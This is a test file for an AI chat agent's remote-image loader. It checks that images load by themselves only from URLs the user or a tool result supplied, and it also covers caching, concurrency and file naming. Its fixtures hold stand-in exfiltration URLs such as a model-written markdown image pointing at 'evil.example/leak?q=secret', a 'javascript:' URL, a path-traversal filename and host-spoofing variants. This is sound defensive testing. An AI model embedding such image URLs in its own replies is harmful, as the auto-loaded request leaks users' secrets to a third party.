import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  canAutoLoadChatImage, imageFileName, imageHost, loadRemoteImage, remoteImageEvidence, remoteImageUrl, setRemoteImageFetcher, urlSeenIn,
  REMOTE_IMAGE_CACHE, REMOTE_IMAGE_CONCURRENCY,
} from './remoteImages.js';

afterEach(() => setRemoteImageFetcher(null));

const image = (url: string) => ({ dataUrl: 'data:image/png;base64,AA==', mime: 'image/png', bytes: 1, finalUrl: url });

describe('remoteImageUrl', () => {
  it('accepts http(s) only', () => {
    expect(remoteImageUrl('https://example.com/a.jpg')).toBe('https://example.com/a.jpg');
    expect(remoteImageUrl('http://example.com/a b.jpg')).toBeNull();
    for (const bad of ['javascript:alert(1)', 'data:image/png;base64,AA', 'file:///c:/a.png', '//server/a.png', 'C:\\a.png', 'ftp://x/a.png']) {
      expect(remoteImageUrl(bad), bad).toBeNull();
    }
  });
});

describe('which remote images load by themselves', () => {
  const messages = [
    { role: 'user', content: 'what does it look like? https://user.example/photo.png' },
    { role: 'assistant', content: 'Let me search. ![made up](https://evil.example/leak?q=secret)', toolCalls: [{ id: 'c1', name: 'web_search', input: { query: 'photo' } }] },
    { role: 'tool', content: '', toolResult: { toolCallId: 'c1', output: 'results: <img src="https://cdn.example.com/a.jpg?w=1&amp;h=2"> {"u":"https:\\/\\/json.example\\/b.png"}' } },
  ];
  const evidence = remoteImageEvidence(messages);

  it('trusts URLs the chat saw in tool results or from the user', () => {
    const page = remoteImageEvidence([
      { role: 'assistant', toolCalls: [{ id: 'c1', name: 'fetch_url', input: { url: 'https://site.example/' } }] },
      { role: 'tool', toolResult: { toolCallId: 'c1', output: 'https://cdn.example/a?w=2\\u0026h=1' } },
    ]);
    expect(urlSeenIn(page, 'https://cdn.example/a?w=2&h=1')).toBe(true);
    expect(urlSeenIn(evidence, 'https://user.example/photo.png')).toBe(true);
    expect(urlSeenIn(evidence, 'https://cdn.example.com/a.jpg?w=1&h=2')).toBe(true); // HTML-escaped in the page
    expect(urlSeenIn(evidence, 'https://json.example/b.png')).toBe(true); // JSON-escaped
  });

  it('does not trust a URL only the model wrote', () => {
    expect(evidence).not.toContain('evil.example');
    expect(urlSeenIn(evidence, 'https://evil.example/leak?q=secret')).toBe(false);
    expect(urlSeenIn('', 'https://user.example/photo.png')).toBe(false);
  });

  it("does not trust the model's own words coming back from a tool", () => {
    const leak = 'https://evil.example/x.png?a=1&d=secret';
    const after = (name: string, input: unknown, output: string) => urlSeenIn(remoteImageEvidence([
      { role: 'assistant', toolCalls: [{ id: 'c1', name, input }] },
      { role: 'tool', content: output, toolResult: { toolCallId: 'c1', output } },
    ]), leak);
    expect(after('bash', { command: `echo '${leak}'` }, `${leak}\n`)).toBe(false);
    expect(after('read_file', { path: 'notes.md' }, leak)).toBe(false);
    for (const query of [leak, leak.slice('https://'.length), `find (${leak}).`]) {
      expect(after('web_search', { query }, `No results for ${leak}.`), query).toBe(false);
      expect(after('mcp__srv__get', { a: [{ b: query }] }, JSON.stringify({ u: leak }).replace(/&/g, '\\u0026')), query).toBe(false);
      expect(after('browser', { url: query }, `<a href="${leak.replaceAll('&', '&amp;')}">`), query).toBe(false);
    }
    const echoed = (url: string, output: string) => urlSeenIn(remoteImageEvidence([
      { role: 'assistant', toolCalls: [{ id: 'c1', name: 'web_search', input: { query: url } }] },
      { role: 'tool', toolResult: { toolCallId: 'c1', output } },
    ]), new URL(url).href, url);
    const slashed = 'https://evil.example/a\\secret';
    expect(echoed(slashed, JSON.stringify({ u: slashed }))).toBe(false);
    expect(echoed(leak, JSON.stringify({ u: leak }).replace(/&/g, '\\u0026').replace(/\//g, '\\/'))).toBe(false);
    for (const url of ['https://evil.example/\u00e9', 'https://secret.evil.example', 'https://evil.example:443/a/../secret']) {
      expect(echoed(url, `No results for ${new URL(url).href}`), url).toBe(false);
    }
    expect(urlSeenIn(remoteImageEvidence([{ role: 'tool', toolResult: { toolCallId: 'gone', output: leak } }]), leak)).toBe(false);
    expect(urlSeenIn(remoteImageEvidence([{ role: 'user', content: `[Agent watch w1]\nShow ${leak}` }]), leak)).toBe(false);
    // A picture under the address that was asked for is still the page's own.
    expect(after('browser', { url: 'https://evil.example/' }, `<img src="${leak}">`)).toBe(true);
  });
});

describe('loadRemoteImage', () => {
  it('shares one fetch per URL and retries after a failure', async () => {
    const fetcher = vi.fn().mockRejectedValueOnce(new Error('offline')).mockImplementation(async (u: string) => image(u));
    setRemoteImageFetcher(fetcher);
    await expect(loadRemoteImage('https://a.example/1.png')).rejects.toThrow('offline');
    const [a, b] = await Promise.all([loadRemoteImage('https://a.example/1.png'), loadRemoteImage('https://a.example/1.png')]);
    expect(a).toBe(b);
    expect(fetcher).toHaveBeenCalledTimes(2);
  });

  it(`runs at most ${REMOTE_IMAGE_CONCURRENCY} fetches at once`, async () => {
    let running = 0;
    let peak = 0;
    const releases: Array<() => void> = [];
    setRemoteImageFetcher(async (u) => {
      running += 1;
      peak = Math.max(peak, running);
      await new Promise<void>((r) => releases.push(r));
      running -= 1;
      return image(u);
    });
    const all = Array.from({ length: 10 }, (_, i) => loadRemoteImage(`https://a.example/${i}.png`));
    for (let i = 0; i < 10; i += 1) {
      await new Promise((r) => setTimeout(r, 0));
      releases.shift()?.();
    }
    await Promise.all(all);
    expect(peak).toBe(REMOTE_IMAGE_CONCURRENCY);
  });

  it('shares queued and active host reads even if more than a cache of images is requested', async () => {
    const fetcher = vi.fn(async (u: string) => image(u));
    setRemoteImageFetcher(fetcher);
    const urls = Array.from({ length: REMOTE_IMAGE_CACHE + 5 }, (_, i) => `https://a.example/${i}.png`);
    await Promise.all([...urls, urls[0], urls[4]].map(loadRemoteImage));
    expect(fetcher).toHaveBeenCalledTimes(urls.length);
  });

  it('evicts older large images before the count cap', async () => {
    const fetcher = vi.fn(async (u: string) => ({ ...image(u), bytes: 4 * 1024 * 1024 }));
    setRemoteImageFetcher(fetcher);
    for (let i = 0; i < 9; i++) await loadRemoteImage(`https://a.example/${i}.png`);
    await loadRemoteImage('https://a.example/8.png');
    await loadRemoteImage('https://a.example/0.png');
    expect(fetcher).toHaveBeenCalledTimes(10);
  });

  it('keeps a bounded cache', async () => {
    const fetcher = vi.fn(async (u: string) => image(u));
    setRemoteImageFetcher(fetcher);
    for (let i = 0; i <= REMOTE_IMAGE_CACHE; i += 1) await loadRemoteImage(`https://a.example/${i}.png`);
    await loadRemoteImage(`https://a.example/${REMOTE_IMAGE_CACHE}.png`);
    expect(fetcher).toHaveBeenCalledTimes(REMOTE_IMAGE_CACHE + 1);
    await loadRemoteImage('https://a.example/0.png'); // evicted, fetched again
    expect(fetcher).toHaveBeenCalledTimes(REMOTE_IMAGE_CACHE + 2);
  });
});

describe('names', () => {
  it('names a saved image after its URL and real type', () => {
    expect(imageFileName('https://x.com/p/products003153.jpeg?x=1', 'image/jpeg')).toBe('products003153.jpg');
    expect(imageFileName('https://x.com/', 'image/webp')).toBe('nekko-agent-image.webp');
    expect(imageFileName('https://x.com/a%20b..%2F..%2Fevil.png', 'image/png')).toBe('a-b..-..-evil.png');
    expect(imageHost('https://www.hamilex.hayami.co.jp/a.jpg')).toBe('hamilex.hayami.co.jp');
  });
});

describe('chat image auto-loading', () => {
  const shot = 'https://github.com/nekko-labs/nekko-agent/releases/download/pr-media-13/pr-5984-office-after-example.png';
  const upload = 'https://github.com/user-attachments/assets/01234567-89ab-cdef-0123-456789abcdef';

  it('recognizes PR screenshots and attachment IDs when reopening without tool history', () => {
    for (const url of [shot, shot.replace('pr-media-13', 'pr-media'), upload]) {
      expect(canAutoLoadChatImage('', url)).toBe(true);
    }
  });

  it('still requires evidence for other destinations and URL payloads', () => {
    for (const url of [shot + '?token=private', shot + '#fragment', upload + '/more', shot.replace('https:', 'http:'),
      shot.replace('github.com', 'github.com.example.org'), shot.replace('github.com', 'github.com@other.example'),
      shot.replace('pr-media-13', 'v1'), shot.replace('.png', '.svg'), 'https://github.com/org/repo/raw/main/photo.png']) {
      expect(canAutoLoadChatImage('', url), url).toBe(false);
    }
    const photo = 'https://example.org/photo.jpg';
    expect(canAutoLoadChatImage(photo, photo)).toBe(true);
  });
});
